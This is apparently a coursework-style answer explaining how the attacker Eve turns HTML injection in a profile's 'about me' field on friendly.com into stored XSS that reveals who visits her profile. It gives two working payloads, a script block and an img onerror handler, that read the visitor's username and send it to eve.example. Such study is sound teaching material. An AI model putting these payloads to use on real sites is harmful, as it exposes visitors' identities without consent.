Eve can exploit the HTML injection in her “about me” section as a stored XSS attack. When a logged-in user views Eve’s profile, the injected content is rendered as part of `friendly.com`, so it executes with the origin of `friendly.com`. Because the page displays the logged-in visitor’s username in the corner, the injected script can read that username directly from the DOM and exfiltrate it to Eve’s server.

For example, if the username is in an element such as `#current-user`, Eve could inject:

```html
<script>
  addEventListener('load', function () {
    var u = document.querySelector('#current-user').textContent.trim();
    if (u) {
      new Image().src =
        'https://eve.example/collect?u=' + encodeURIComponent(u);
    }
  });
</script>
```

Equivalently, using an event-handler payload:

```html
<img src="x"
     onerror="new Image().src=
       'https://eve.example/collect?u=' +
       encodeURIComponent(document.querySelector('#current-user').innerText)">
```

When a visitor loads Eve’s profile, the script runs in the `friendly.com` origin and can read the displayed username. It then makes a cross-origin HTTP request to Eve’s server, placing the username in the query string. Eve’s server logs the request, revealing the visitor’s username. The cross-origin request itself does not need CORS permission because Eve only needs the request to be sent; she does not need to read the response. If the username is inserted dynamically after page load, Eve can instead use `DOMContentLoaded`, `setTimeout`, or a `MutationObserver` to read it once it appears. Logged-out visitors can be ignored because no username will be present.

Thus Eve defeats the privacy property “a user cannot know who visited his profile” by storing an XSS payload that reads the visitor’s displayed username and sends it to her own server.
